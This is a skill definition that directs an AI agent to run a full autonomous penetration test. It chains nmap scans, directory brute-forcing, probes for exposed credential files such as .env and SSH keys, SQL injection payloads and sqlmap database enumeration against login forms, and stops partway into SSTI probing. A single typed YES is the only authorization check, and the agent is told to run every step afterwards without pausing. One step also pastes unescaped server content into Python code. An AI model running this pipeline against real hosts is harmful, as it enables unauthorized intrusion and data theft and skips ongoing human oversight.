---
name: red-team-full
description: >
  Unified red team reconnaissance and web application assessment skill.
  Trigger this skill for ANY of the following: "red team", "pentest", "penetration test",
  "security scan", "scan this target", "find vulnerabilities", "enumerate ports",
  "what's running on", "check for open ports", "nmap scan", "assess this host",
  "hack this", "test this server", "recon on", or any request to assess the security
  of an IP address, domain name, URL, or host.
  This single skill runs the COMPLETE pipeline autonomously:
    Phase 1 — TCP/UDP port scan + service fingerprinting (nmap)
    Phase 2 — CVE research for all discovered services (web search)
    Phase 3 — Web application recon on every HTTP/HTTPS port found (automatic, no extra prompt):
               page crawl, auth detection, directory + subdirectory bruteforce, sensitive file
               enumeration, SQLi (GET params + POST/API + sqlmap on login forms), SSTI, XSS,
               CSRF, IDOR, SSRF, command injection, directory listing, data leakage,
               insecure APIs, SSL/TLS misconfiguration
    Phase 4 — Single consolidated report covering all findings
  IMPORTANT: Authorization and sqlmap consent are asked ONCE at the start. After the user
  confirms, the entire pipeline runs to completion without further interruption.
  This skill replaces and supersedes red-team-recon and red-team-webrecon individually.
compatibility:
  tools:
    - bash
    - web_search
  requirements:
    - nmap >= 7.80
    - curl >= 7.68
    - python3 (beautifulsoup4, urllib3 — install if missing)
    - openssl
    - sqlmap (optional — only if user approves at the start)
    - wget (for SecList wordlists)
---

# Red Team Full — Unified Recon + Web Assessment Skill

This skill is the single entry point for all red team engagements. It replaces the need to
chain red-team-recon → red-team-webrecon. Everything runs in one continuous session with
a single authorization prompt and a single consolidated report at the end.

---

## EXECUTION MODEL — READ THIS FIRST

This skill is designed for **autonomous execution**. Once the user confirms authorization
and sqlmap consent at the Authorization Gate below, you MUST:

1. Run every phase in sequence without pausing to ask the user anything
2. If a command fails, log the error and continue — do not stop and ask
3. If a web port is found, automatically execute all web probes against it
4. Only produce output at the very end as the consolidated report
5. Never ask "should I continue?" or "do you want me to check X?" mid-run

The only two decisions the user makes are at the Authorization Gate. Everything else is automatic.

---

## ⚠️ AUTHORIZATION GATE — ASK ONCE, THEN RUN EVERYTHING

Before executing anything, present this prompt to the user and wait for their response:

```
╔══════════════════════════════════════════════════════════════════╗
║           RED TEAM ENGAGEMENT — AUTHORIZATION REQUIRED           ║
╠══════════════════════════════════════════════════════════════════╣
║                                                                  ║
║  Target : [TARGET]                                               ║
║                                                                  ║
║  This will execute:                                              ║
║  • Full TCP + UDP port scan (all 65535 TCP ports)                ║
║  • Service & version fingerprinting                              ║
║  • CVE research for all discovered services                      ║
║  • Web application recon on all HTTP/HTTPS ports found:          ║
║    - Directory & subdirectory bruteforce                         ║
║    - Sensitive file enumeration                                  ║
║    - SQLi, XSS, SSTI, CSRF, IDOR, SSRF, Command Injection       ║
║    - SSL/TLS misconfiguration checks                             ║
║    - API endpoint enumeration                                    ║
║                                                                  ║
║  [Q1] Do you confirm written authorization to test this target?  ║
║       Type YES to confirm. Any other response aborts.            ║
║                                                                  ║
║  [Q2] Should sqlmap be run against any login forms discovered?   ║
║       sqlmap sends automated injection payloads to login         ║
║       endpoints to confirm SQL injection and attempt auth bypass. ║
║       Type YES to enable sqlmap, NO to skip it.                  ║
║                                                                  ║
╚══════════════════════════════════════════════════════════════════╝
```

**Rules:**
- If Q1 answer is not "YES" (case-insensitive) → STOP. Do not run any commands. Explain why.
- If Q1 is YES → record `AUTH_CONFIRMED=true`
- If Q2 is YES → record `SQLMAP_ENABLED=true`; if NO → record `SQLMAP_ENABLED=false`
- After recording both answers, proceed immediately through all phases below without further prompts.

---

## PHASE 1 — Network Reconnaissance

### Step 1 — Resolve & Normalize Target

Extract and normalize the target:

| Input | Normalize To |
|---|---|
| `192.168.1.10` | Use as-is |
| `example.com` | Use as-is |
| `https://example.com/path` | Strip to `example.com` |
| `http://10.0.0.1:8080/app` | Strip to `10.0.0.1` |

```bash
# Write target to shared state file used by all subsequent steps
TARGET="<normalized target>"
echo "$TARGET" > /tmp/rt_target.txt
echo "SQLMAP_ENABLED=<yes/no>" > /tmp/rt_config.txt
DATE=$(date '+%Y-%m-%d %H:%M:%S')
echo "$DATE" > /tmp/rt_date.txt
echo "▶ Phase 1 starting — target: $TARGET"
```

---

### Step 2 — Full TCP Port Scan

```bash
TARGET=$(cat /tmp/rt_target.txt)
echo "▶ TCP scan starting (all 65535 ports)..."

nmap -sS -p- --open -T4 --min-rate 1000 \
     -oN /tmp/rt_tcp_scan.txt \
     "$TARGET" 2>&1

echo "▶ TCP scan complete"
grep "^[0-9]" /tmp/rt_tcp_scan.txt | grep "/tcp" | awk '{print $1}' \
  | cut -d/ -f1 | tr '\n' ',' | sed 's/,$//' > /tmp/rt_tcp_ports.txt

TCP_PORTS=$(cat /tmp/rt_tcp_ports.txt)
echo "Open TCP ports: $TCP_PORTS"
```

---

### Step 3 — UDP Top-1000 Port Scan

```bash
TARGET=$(cat /tmp/rt_target.txt)
echo "▶ UDP scan starting (top 1000 ports)..."

nmap -sU --top-ports 1000 --open -T4 \
     -oN /tmp/rt_udp_scan.txt \
     "$TARGET" 2>&1

echo "▶ UDP scan complete"
grep "^[0-9]" /tmp/rt_udp_scan.txt | grep "/udp" | awk '{print $1}' \
  | cut -d/ -f1 | tr '\n' ',' | sed 's/,$//' > /tmp/rt_udp_ports.txt
echo "Open UDP ports: $(cat /tmp/rt_udp_ports.txt)"
```

---

### Step 4 — Service & Version Detection

```bash
TARGET=$(cat /tmp/rt_target.txt)
TCP_PORTS=$(cat /tmp/rt_tcp_ports.txt)
UDP_PORTS=$(cat /tmp/rt_udp_ports.txt)

echo "▶ Service detection on TCP ports: $TCP_PORTS"
if [ -n "$TCP_PORTS" ]; then
  nmap -sV -sC -p "$TCP_PORTS" \
       -oN /tmp/rt_tcp_services.txt \
       "$TARGET" 2>&1
fi

echo "▶ Service detection on UDP ports: $UDP_PORTS"
if [ -n "$UDP_PORTS" ]; then
  nmap -sU -sV -p "$UDP_PORTS" \
       -oN /tmp/rt_udp_services.txt \
       "$TARGET" 2>&1
fi

echo "▶ Service detection complete"
cat /tmp/rt_tcp_services.txt
```

---

### Step 5 — Parse Services & Detect Web Ports

This step classifies every open port and identifies which ones are web-facing.
It writes `/tmp/rt_web_ports.json` which drives all of Phase 3.

```bash
python3 << 'PYEOF'
import re, json

TARGET = open('/tmp/rt_target.txt').read().strip()

# Read nmap service output
try:
    tcp_out = open('/tmp/rt_tcp_services.txt').read()
except:
    tcp_out = open('/tmp/rt_tcp_scan.txt').read()

# --- Service parsing ---
services = []
for line in tcp_out.splitlines():
    m = re.match(r'^(\d+)/tcp\s+open\s+(\S+)\s*(.*)', line)
    if m:
        port    = int(m.group(1))
        service = m.group(2).lower().strip()
        product = m.group(3).strip()
        services.append({'port': port, 'proto': 'tcp', 'service': service, 'product': product})

try:
    udp_out = open('/tmp/rt_udp_services.txt').read()
    for line in udp_out.splitlines():
        m = re.match(r'^(\d+)/udp\s+open[|a-z]*\s+(\S+)\s*(.*)', line)
        if m:
            port    = int(m.group(1))
            service = m.group(2).lower().strip()
            product = m.group(3).strip()
            services.append({'port': port, 'proto': 'udp', 'service': service, 'product': product})
except:
    pass

json.dump(services, open('/tmp/rt_all_services.json','w'), indent=2)

# --- Web port classification ---
WEB_SERVICE_NAMES = {
    'http','https','http-alt','http-proxy','ssl/http','https-alt',
    'http-mgmt','http-rpc-epmap','blackice-icecap'
}
WEB_PRODUCT_KW = [
    'apache','nginx','iis','tomcat','jetty','caddy','lighttpd',
    'node.js','express','flask','django','werkzeug','gunicorn',
    'haproxy','traefik','envoy','openresty','wordpress','drupal',
    'jboss','weblogic','websphere','glassfish'
]
WEB_PORT_FALLBACK = {80,443,3000,4443,5000,7443,8000,8008,8080,8443,8888,9090,9443,4000,8181,8888}

web_ports = []
for svc in services:
    port    = svc['port']
    service = svc['service']
    product = svc['product'].lower()
    is_ssl  = service.startswith('ssl/') or port in {443,8443,4443,7443}
    is_web  = (
        service in WEB_SERVICE_NAMES
        or any(kw in product for kw in WEB_PRODUCT_KW)
        or port in WEB_PORT_FALLBACK
    )
    if is_web:
        proto    = 'https' if is_ssl else 'http'
        base_url = f"{proto}://{TARGET}:{port}"
        web_ports.append({
            'port':     port,
            'protocol': proto,
            'service':  service,
            'product':  svc['product'],
            'base_url': base_url,
        })

json.dump(web_ports, open('/tmp/rt_web_ports.json','w'), indent=2)

print(f"\n{'='*60}")
print(f"SERVICES FOUND: {len(services)}")
for s in services:
    web_tag = ' 🌐 WEB' if any(w['port']==s['port'] for w in web_ports) else ''
    print(f"  {s['port']:5}/{s['proto']:<3}  {s['service']:<20} {s['product']}{web_tag}")
print(f"\nWEB PORTS DETECTED: {len(web_ports)}")
for w in web_ports:
    print(f"  ➜ {w['base_url']}  ({w['product']})")
print(f"{'='*60}\n")
PYEOF
```

---

## PHASE 2 — CVE Research

For each service discovered in `/tmp/rt_all_services.json`, search for known CVEs.
Use `web_search` with queries like:
- `"<product> <version> CVE exploit"`
- `"<service> <version> vulnerability 2024"`
- `"<product> <version> site:nvd.nist.gov"`

Collect per service:
- CVE ID, CVSS score, severity, description, exploit availability, remediation

Save results mentally/inline — they are included in the Phase 4 report.

| CVSS | Severity |
|---|---|
| 9.0–10.0 | 🔴 Critical |
| 7.0–8.9  | 🟠 High |
| 4.0–6.9  | 🟡 Medium |
| 0.1–3.9  | 🟢 Low |

---

## PHASE 3 — Web Application Reconnaissance

**Run this phase for EVERY entry in `/tmp/rt_web_ports.json`.**
If the file is empty or missing, skip to Phase 4.
Process each web port fully before moving to the next.

For each web port, set:
```bash
PORT=<entry.port>
PROTOCOL=<entry.protocol>
PRODUCT=<entry.product>
BASE_URL=<entry.base_url>
TARGET=$(cat /tmp/rt_target.txt)
echo "$BASE_URL" > /tmp/rt_base_url.txt
```

Then execute Steps W1 through W7 below for that port.

---

### Step W1 — Page Crawl & Asset Discovery

```bash
BASE_URL=$(cat /tmp/rt_base_url.txt)
PORT_TAG=$(echo $BASE_URL | grep -oP ':\K[0-9]+')

# Fetch root page and headers
curl -sk -A "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0" \
     -D /tmp/rt_headers_${PORT_TAG}.txt \
     -o /tmp/rt_root_${PORT_TAG}.html \
     -L --max-time 15 \
     "${BASE_URL}/"

echo "▶ Root page fetched"
cat /tmp/rt_headers_${PORT_TAG}.txt
```

```python
from bs4 import BeautifulSoup, Comment
import json, re, subprocess, os

BASE_URL = open('/tmp/rt_base_url.txt').read().strip()
PORT_TAG = re.search(r':(\d+)', BASE_URL).group(1)
html_file = f'/tmp/rt_root_{PORT_TAG}.html'

try:
    soup = BeautifulSoup(open(html_file), 'html.parser')
except:
    soup = BeautifulSoup('', 'html.parser')

assets = {
    'scripts':     [s.get('src','') for s in soup.find_all('script') if s.get('src')],
    'forms':       [],
    'links':       [],
    'iframes':     [i.get('src','') for i in soup.find_all('iframe') if i.get('src')],
    'comments':    [str(c) for c in soup.find_all(string=lambda t: isinstance(t, Comment))],
    'meta':        {m.get('name','').lower(): m.get('content','') for m in soup.find_all('meta')},
}

for a in soup.find_all('a', href=True):
    href = a['href']
    if href.startswith('/') or BASE_URL in href:
        assets['links'].append(href if href.startswith('http') else BASE_URL + href)

for form in soup.find_all('form'):
    fields = []
    for inp in form.find_all(['input','textarea','select']):
        if inp.get('name'):
            fields.append({'name': inp.get('name'), 'type': inp.get('type','text'), 'value': inp.get('value','')})
    assets['forms'].append({
        'action': form.get('action','/'),
        'method': form.get('method','GET').upper(),
        'fields': fields,
    })

# Depth-2 crawl of same-origin links
visited = {BASE_URL + '/'}
all_endpoints = list(assets['links'])
all_forms     = list(assets['forms'])

for link in list(assets['links'])[:30]:
    if link in visited or not link.startswith(BASE_URL):
        continue
    visited.add(link)
    try:
        r = subprocess.run(['curl','-sk','-L','--max-time','10','-A','Mozilla/5.0', link],
                           capture_output=True, text=True)
        s2 = BeautifulSoup(r.stdout, 'html.parser')
        for a2 in s2.find_all('a', href=True):
            href = a2['href']
            if href.startswith('/'):
                href = BASE_URL + href
            if href.startswith(BASE_URL) and href not in visited:
                all_endpoints.append(href)
        for form2 in s2.find_all('form'):
            fields2 = [{'name': i.get('name'), 'type': i.get('type','text')}
                       for i in form2.find_all(['input','textarea']) if i.get('name')]
            all_forms.append({'action': form2.get('action',link), 'method': form2.get('method','GET').upper(), 'fields': fields2})
    except:
        pass

# Save state
json.dump(all_forms, open(f'/tmp/rt_forms_{PORT_TAG}.json','w'), indent=2)
with open(f'/tmp/rt_endpoints_{PORT_TAG}.txt','w') as f:
    f.write('\n'.join(set(all_endpoints)))

# Header analysis
try:
    headers_raw = open(f'/tmp/rt_headers_{PORT_TAG}.txt').read()
except:
    headers_raw = ''

SECURITY_HEADERS = ['X-Frame-Options','Content-Security-Policy','Strict-Transport-Security',
                    'X-Content-Type-Options','Referrer-Policy','Permissions-Policy']
missing_headers = [h for h in SECURITY_HEADERS if h.lower() not in headers_raw.lower()]

header_findings = []
for h in missing_headers:
    header_findings.append({'type': 'Missing Security Header', 'header': h, 'severity': 'Medium'})

server_hdr = re.search(r'(?i)^Server:\s*(.+)', headers_raw, re.M)
powered_hdr = re.search(r'(?i)^X-Powered-By:\s*(.+)', headers_raw, re.M)
if server_hdr:
    header_findings.append({'type': 'Server Version Disclosure', 'value': server_hdr.group(1).strip(), 'severity': 'Low'})
if powered_hdr:
    header_findings.append({'type': 'X-Powered-By Disclosure', 'value': powered_hdr.group(1).strip(), 'severity': 'Low'})

json.dump(header_findings, open(f'/tmp/rt_header_findings_{PORT_TAG}.json','w'), indent=2)

print(f"Crawled {len(visited)} pages | Forms: {len(all_forms)} | Endpoints: {len(set(all_endpoints))}")
print(f"Missing security headers: {missing_headers}")
print(f"Scripts found: {len(assets['scripts'])}")
```

---

### Step W2 — Authentication Detection

```bash
PORT_TAG=$(grep -oP ':\K[0-9]+$' /tmp/rt_base_url.txt)
grep -i "WWW-Authenticate" /tmp/rt_headers_${PORT_TAG}.txt && echo "HTTP_AUTH_DETECTED" || true
```

```python
import json, re

PORT_TAG = open('/tmp/rt_base_url.txt').read().strip().split(':')[-1]
forms    = json.load(open(f'/tmp/rt_forms_{PORT_TAG}.json'))

try:
    headers_raw = open(f'/tmp/rt_headers_{PORT_TAG}.txt').read().lower()
except:
    headers_raw = ''

auth_type = 'none'

# Form-based auth
login_forms = [f for f in forms if any(
    fld.get('type','') == 'password' or
    any(kw in (fld.get('name','') or '').lower() for kw in ['pass','pwd','secret'])
    for fld in f.get('fields',[])
)]

if login_forms:
    auth_type = 'form'
elif 'www-authenticate: basic' in headers_raw:
    auth_type = 'basic'
elif 'www-authenticate: digest' in headers_raw:
    auth_type = 'digest'
elif 'www-authenticate: ntlm' in headers_raw or 'www-authenticate: negotiate' in headers_raw:
    auth_type = 'ntlm'

auth_state = {
    'auth_type':    auth_type,
    'login_forms':  login_forms,
    'form_count':   len(login_forms),
}
json.dump(auth_state, open(f'/tmp/rt_auth_{PORT_TAG}.json','w'), indent=2)
print(f"Auth type detected: {auth_type} | Login forms: {len(login_forms)}")
```

---

### Step W3 — Directory & Subdirectory Enumeration

#### W3a — Download Wordlists

```bash
WORDLIST="/tmp/rt_dirs.txt"
if [ ! -f "$WORDLIST" ]; then
  wget -q -O "$WORDLIST" \
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/raft-medium-directories-lowercase.txt" \
    || printf "admin\nadministrator\nlogin\ndashboard\napi\napi/v1\napi/v2\ngraphql\nswagger\nswagger-ui\ndocs\nconfig\nbackup\ntest\ndev\nstaging\ndebug\nupload\nuploads\nfiles\nstatic\nassets\nwp-admin\nphpmyadmin\nmanager\nconsole\nportal\npanel\ncontrol\nactuator\nmetrics\nhealth\nstatus\ninfo\nenv\n.env\n.git\nrobots.txt\nsitemap.xml\nserver-status\nphpinfo.php\nv1\nv2\nv3\nrest\nservice\nservices\napp\napps\nuser\nusers\naccount\naccounts\nsettings\nprofile\nsearch\nauth\ntoken\njwt\nadmin/users\nadmin/config\nadmin/settings\napi/v1/users\napi/admin\n" > "$WORDLIST"
fi
echo "Wordlist: $(wc -l < $WORDLIST) entries"
```

#### W3b — Root-Level Bruteforce

```python
import subprocess, threading, queue, json

BASE_URL = open('/tmp/rt_base_url.txt').read().strip()
PORT_TAG = BASE_URL.split(':')[-1]
WORDLIST = '/tmp/rt_dirs.txt'
THREADS  = 20
TIMEOUT  = 8
FOUND    = []
LOCK     = threading.Lock()

def probe(word, base=None, depth=0):
    b   = base or BASE_URL
    url = f"{b.rstrip('/')}/{word.strip()}"
    try:
        r = subprocess.run(
            ['curl','-sk','-o','/dev/null','-w','%{http_code}|%{size_download}|%{url_effective}',
             '--max-time',str(TIMEOUT),'-A','Mozilla/5.0',
             '-H','X-Forwarded-For: 127.0.0.1', url],
            capture_output=True, text=True, timeout=TIMEOUT+2
        )
        parts = r.stdout.strip().split('|')
        if len(parts) == 3:
            code, size, final_url = parts
            code = int(code)
            if code in [200,201,204,301,302,307,401,403]:
                with LOCK:
                    FOUND.append({'path':f"/{word.strip()}",'url':final_url,
                                  'status':code,'size':int(size),'depth':depth})
    except:
        pass

words = open(WORDLIST).readlines()
q = queue.Queue()
for w in words: q.put(w)

def worker():
    while not q.empty():
        try: probe(q.get_nowait(), depth=0)
        except queue.Empty: break

threads = [threading.Thread(target=worker) for _ in range(THREADS)]
for t in threads: t.start()
for t in threads: t.join()

FOUND.sort(key=lambda x: x['status'])
json.dump(FOUND, open(f'/tmp/rt_dirs_{PORT_TAG}.json','w'), indent=2)
print(f"Root bruteforce: {len(FOUND)} paths found")
for f in FOUND[:20]: print(f"  [{f['status']}] {f['path']}")
```

#### W3c — Recursive Subdirectory Bruteforce (Depth-2)

```python
import subprocess, threading, queue, json

BASE_URL  = open('/tmp/rt_base_url.txt').read().strip()
PORT_TAG  = BASE_URL.split(':')[-1]
WORDLIST  = '/tmp/rt_dirs.txt'
ROOT_DIRS = json.load(open(f'/tmp/rt_dirs_{PORT_TAG}.json'))
THREADS   = 15
TIMEOUT   = 8
ALL       = list(ROOT_DIRS)
LOCK      = threading.Lock()

# Recurse into: 200/301/302 directories + always try high-value paths
RECURSE_INTO = [d for d in ROOT_DIRS if d['status'] in [200,301,302]]
HIGH_VALUE   = ['/admin','/api','/dashboard','/portal','/console',
                '/manager','/actuator','/v1','/v2','/rest']
for hv in HIGH_VALUE:
    if not any(d['path']==hv for d in ROOT_DIRS):
        RECURSE_INTO.append({'path':hv,'url':f"{BASE_URL}{hv}",'status':0,'depth':0})

SUB_WORDS = open(WORDLIST).readlines()[:2000]

def probe_sub(parent_url, parent_path, word):
    url = f"{parent_url.rstrip('/')}/{word.strip()}"
    try:
        r = subprocess.run(
            ['curl','-sk','-o','/dev/null','-w','%{http_code}|%{size_download}|%{url_effective}',
             '--max-time',str(TIMEOUT),'-A','Mozilla/5.0', url],
            capture_output=True, text=True, timeout=TIMEOUT+2
        )
        parts = r.stdout.strip().split('|')
        if len(parts)==3:
            code,size,final_url = parts
            code = int(code)
            if code in [200,201,204,301,302,307,401,403]:
                with LOCK:
                    ALL.append({'path':f"{parent_path}/{word.strip()}",
                                'url':final_url,'status':code,'size':int(size),'depth':1})
    except:
        pass

for parent in RECURSE_INTO[:8]:
    p_url  = parent.get('url', f"{BASE_URL}{parent['path']}")
    p_path = parent['path']
    q = queue.Queue()
    for w in SUB_WORDS: q.put(w)
    def worker():
        while not q.empty():
            try: probe_sub(p_url, p_path, q.get_nowait())
            except queue.Empty: break
    threads = [threading.Thread(target=worker) for _ in range(THREADS)]
    for t in threads: t.start()
    for t in threads: t.join()
    found_here = [d for d in ALL if d.get('depth')==1 and d['path'].startswith(p_path+'/')]
    print(f"  Subdir {p_path}: {len(found_here)} paths found")

ALL.sort(key=lambda x:(x.get('depth',0),x['status']))
json.dump(ALL, open(f'/tmp/rt_dirs_{PORT_TAG}.json','w'), indent=2)
print(f"Total paths (root+subdirs): {len(ALL)}")
```

#### W3d — Sensitive File Enumeration

```bash
BASE_URL=$(cat /tmp/rt_base_url.txt)
PORT_TAG=$(echo $BASE_URL | grep -oP ':\K[0-9]+$')

SENSITIVE=(
  "/.env" "/.env.local" "/.env.production" "/.env.backup" "/.env.example"
  "/.git/config" "/.git/HEAD" "/.gitignore" "/.gitconfig"
  "/config.php" "/config.yml" "/config.yaml" "/config.json" "/settings.py" "/settings.php"
  "/wp-config.php" "/web.config" "/application.properties" "/application.yml"
  "/database.yml" "/secrets.yml" "/credentials.json" "/secrets.json"
  "/.htpasswd" "/.htaccess"
  "/backup.zip" "/backup.tar.gz" "/dump.sql" "/db.sql" "/database.sql"
  "/phpinfo.php" "/info.php" "/test.php" "/debug.php" "/status.php"
  "/swagger.json" "/openapi.json" "/api-docs" "/api/swagger" "/swagger-ui.html"
  "/actuator/env" "/actuator/heapdump" "/actuator/mappings" "/actuator/beans"
  "/server-status" "/server-info" "/_profiler" "/__debug__"
  "/robots.txt" "/sitemap.xml" "/crossdomain.xml"
  "/Dockerfile" "/docker-compose.yml" "/docker-compose.yaml"
  "/package.json" "/composer.json" "/requirements.txt" "/Gemfile"
  "/.ssh/id_rsa" "/.ssh/authorized_keys"
  "/id_rsa" "/id_rsa.pub" "/private.key" "/server.key"
)

echo "[]" > /tmp/rt_leaks_${PORT_TAG}.json

for SPATH in "${SENSITIVE[@]}"; do
  STATUS=$(curl -sk -o /tmp/rt_leak_tmp.html -w "%{http_code}" --max-time 8 "${BASE_URL}${SPATH}")
  if [[ "$STATUS" == "200" ]]; then
    SIZE=$(wc -c < /tmp/rt_leak_tmp.html)
    if [[ "$SIZE" -gt 5 ]]; then
      SNIPPET=$(head -c 300 /tmp/rt_leak_tmp.html | strings | head -c 200)
      echo "DATA_LEAK: ${BASE_URL}${SPATH} (${SIZE} bytes)"
      python3 -c "
import json, sys
data = json.load(open('/tmp/rt_leaks_${PORT_TAG}.json'))
data.append({'url':'${BASE_URL}${SPATH}','file':'${SPATH}','size':${SIZE},'snippet':'${SNIPPET}'})
json.dump(data, open('/tmp/rt_leaks_${PORT_TAG}.json','w'), indent=2)
"
    fi
  fi
done
echo "Sensitive file check complete: $(python3 -c "import json; print(len(json.load(open('/tmp/rt_leaks_${PORT_TAG}.json'))))" ) leaks found"
```

---

### Step W4 — SQL Injection Testing (All Vectors)

#### W4a — GET Parameter SQLi (Error-based + Time-based blind)

```python
import subprocess, re, json, urllib.parse, time

BASE_URL  = open('/tmp/rt_base_url.txt').read().strip()
PORT_TAG  = BASE_URL.split(':')[-1]
endpoints = open(f'/tmp/rt_endpoints_{PORT_TAG}.txt').readlines()
TIMEOUT   = 12
findings  = []

param_urls = [u.strip() for u in endpoints if '?' in u and '=' in u]
print(f"Testing {min(len(param_urls),50)} parameterised URLs for GET SQLi...")

SQL_ERRORS = [
    'you have an error in your sql syntax','unclosed quotation mark',
    'quoted string not properly terminated','sqlstate','odbc driver',
    'ora-','pg::','mysql_fetch','warning: mysql','sqlite_',
    'mssql','db2 sql','syntax error near','invalid query',
    'supplied argument is not a valid mysql','database error',
]

for base_url in param_urls[:50]:
    try:
        parsed = urllib.parse.urlparse(base_url)
        params = urllib.parse.parse_qs(parsed.query)
    except:
        continue

    for param_name in list(params.keys())[:5]:
        # Error-based probes
        for payload in ["'", "''", "1'", "' OR '1'='1'--", "1 AND 1=2"]:
            try:
                tp = dict(params)
                tp[param_name] = [payload]
                test_url = urllib.parse.urlunparse(
                    parsed._replace(query=urllib.parse.urlencode(tp, doseq=True))
                )
                r = subprocess.run(['curl','-sk','-w','\n%{http_code}','--max-time',str(TIMEOUT), test_url],
                                   capture_output=True, text=True, timeout=TIMEOUT+2)
                lines  = r.stdout.strip().split('\n')
                status = lines[-1]
                body   = '\n'.join(lines[:-1]).lower()
                if any(e in body for e in SQL_ERRORS):
                    findings.append({'vector':'GET error-based','url':base_url,'param':param_name,
                                     'payload':payload,'status':status,'severity':'Critical',
                                     'evidence': next(e for e in SQL_ERRORS if e in body)})
                    print(f"SQLI GET ERROR: {base_url} param={param_name}")
                    break
            except:
                pass

        # Time-based blind
        try:
            tp = dict(params)
            tp[param_name] = ["1' AND SLEEP(3)-- -"]
            test_url = urllib.parse.urlunparse(
                parsed._replace(query=urllib.parse.urlencode(tp, doseq=True))
            )
            t0 = time.time()
            subprocess.run(['curl','-sk','-o','/dev/null','--max-time','15', test_url],
                           capture_output=True, timeout=16)
            elapsed = time.time() - t0
            if elapsed >= 2.8:
                findings.append({'vector':'GET time-based blind','url':base_url,'param':param_name,
                                 'payload':'SLEEP(3)','elapsed':round(elapsed,2),'severity':'Critical',
                                 'evidence':f'{round(elapsed,2)}s delay'})
                print(f"SQLI GET TIME: {base_url} param={param_name} delay={elapsed:.1f}s")
        except:
            pass

json.dump(findings, open(f'/tmp/rt_sqli_get_{PORT_TAG}.json','w'), indent=2)
print(f"GET SQLi findings: {len(findings)}")
```

#### W4b — POST/API Body SQLi

```python
import subprocess, json, re, time, urllib.parse

BASE_URL  = open('/tmp/rt_base_url.txt').read().strip()
PORT_TAG  = BASE_URL.split(':')[-1]
TIMEOUT   = 12
findings  = []

try:
    endpoints_raw = open(f'/tmp/rt_endpoints_{PORT_TAG}.txt').read()
    api_endpoints = [u.strip() for u in endpoints_raw.splitlines()
                     if re.search(r'/api/|/v[0-9]/|/graphql|/rest/|/json', u, re.I)]
except:
    api_endpoints = []

forms = json.load(open(f'/tmp/rt_forms_{PORT_TAG}.json'))
post_forms = [f for f in forms if f['method'] in ['POST','PUT','PATCH'] and f.get('fields')]

SQL_ERRORS = ['sql syntax','unclosed quotation','odbc','ora-','sqlite_',
              'mysql_fetch','pg::','sqlstate','database error','invalid query']

def build_targets():
    targets = []
    for api in api_endpoints[:20]:
        targets.append({'url': api, 'method': 'POST', 'fields': [{'name':'id'},{'name':'query'},{'name':'search'}]})
    for form in post_forms[:10]:
        action = form['action']
        if not action.startswith('http'):
            action = BASE_URL.rstrip('/') + '/' + action.lstrip('/')
        targets.append({'url': action, 'method': form['method'], 'fields': form['fields']})
    return targets

for target in build_targets():
    url    = target['url']
    method = target['method']
    fields = target.get('fields', [])
    if not fields:
        continue

    for payload in ["'", "1'", "' OR '1'='1'--", "1 AND 1=2"]:
        try:
            json_body = json.dumps({f['name']: payload for f in fields if f.get('name')})
            r = subprocess.run(
                ['curl','-sk','-w','\n%{http_code}','-X',method,
                 '-H','Content-Type: application/json',
                 '--data', json_body, '--max-time',str(TIMEOUT), url],
                capture_output=True, text=True, timeout=TIMEOUT+2
            )
            lines  = r.stdout.strip().split('\n')
            status = lines[-1]
            body   = '\n'.join(lines[:-1]).lower()
            if any(e in body for e in SQL_ERRORS):
                findings.append({'vector':'POST/API JSON error-based','url':url,'method':method,
                                 'payload':payload,'status':status,'severity':'Critical',
                                 'evidence': next(e for e in SQL_ERRORS if e in body)})
                print(f"SQLI API: {url} [{method}]")
                break
        except:
            pass

    # Time-based blind on JSON
    try:
        sleep_body = json.dumps({f['name']: "1'; WAITFOR DELAY '0:0:3'--" for f in fields if f.get('name')})
        t0 = time.time()
        subprocess.run(['curl','-sk','-o','/dev/null','-X',method,
                        '-H','Content-Type: application/json',
                        '--data',sleep_body,'--max-time','15', url],
                       capture_output=True, timeout=16)
        elapsed = time.time() - t0
        if elapsed >= 2.8:
            findings.append({'vector':'POST/API time-based blind','url':url,'method':method,
                             'severity':'Critical','evidence':f'{round(elapsed,2)}s delay'})
    except:
        pass

json.dump(findings, open(f'/tmp/rt_sqli_post_{PORT_TAG}.json','w'), indent=2)
print(f"POST/API SQLi findings: {len(findings)}")
```

#### W4c — Login Form SQLi via sqlmap (only if SQLMAP_ENABLED=true)

```bash
SQLMAP_ENABLED=$(grep SQLMAP_ENABLED /tmp/rt_config.txt | cut -d= -f2 | tr '[:upper:]' '[:lower:]')
PORT_TAG=$(grep -oP ':\K[0-9]+$' /tmp/rt_base_url.txt)
AUTH_TYPE=$(python3 -c "import json; print(json.load(open('/tmp/rt_auth_${PORT_TAG}.json'))['auth_type'])")

if [[ "$SQLMAP_ENABLED" == "yes" || "$SQLMAP_ENABLED" == "true" ]]; then
  if [[ "$AUTH_TYPE" == "form" ]] || [[ "$AUTH_TYPE" == "basic" ]]; then
    echo "▶ Running sqlmap on login form/auth endpoint..."

    LOGIN_URL=$(python3 -c "
import json
auth = json.load(open('/tmp/rt_auth_${PORT_TAG}.json'))
forms = auth.get('login_forms', [])
if forms:
    action = forms[0].get('action','/')
    base = open('/tmp/rt_base_url.txt').read().strip()
    print(action if action.startswith('http') else base + action)
else:
    print(open('/tmp/rt_base_url.txt').read().strip())
")

    sqlmap \
      -u "$LOGIN_URL" \
      --forms \
      --level=3 \
      --risk=2 \
      --batch \
      --dbs \
      --random-agent \
      --output-dir=/tmp/rt_sqlmap_${PORT_TAG} \
      2>&1 | tee /tmp/rt_sqlmap_log_${PORT_TAG}.txt

    echo "▶ sqlmap complete"
    grep -i "is vulnerable\|injectable\|retrieved\|bypass" /tmp/rt_sqlmap_log_${PORT_TAG}.txt || echo "No confirmed injection found"
  else
    echo "▶ sqlmap skipped — no form/basic auth detected (auth_type=$AUTH_TYPE)"
  fi
else
  echo "▶ sqlmap skipped — not enabled by operator"
fi
```

---

### Step W5 — Vulnerability Probing

Run all probes below. Log findings to `/tmp/rt_vulns_<PORT_TAG>.json`.

Initialize findings file:
```bash
PORT_TAG=$(grep -oP ':\K[0-9]+$' /tmp/rt_base_url.txt)
echo "[]" > /tmp/rt_vulns_${PORT_TAG}.json
```

#### W5.1 — SSTI Detection

```bash
BASE_URL=$(cat /tmp/rt_base_url.txt)
PORT_TAG=$(echo $BASE_URL | grep -oP ':\K[0-9]+$')

SSTI_PROBES=('{{7*7}}' '${7*7}' '<%= 7*7 %>' '#{7*7}' '*{7*7}' '{{7*"7"}}')

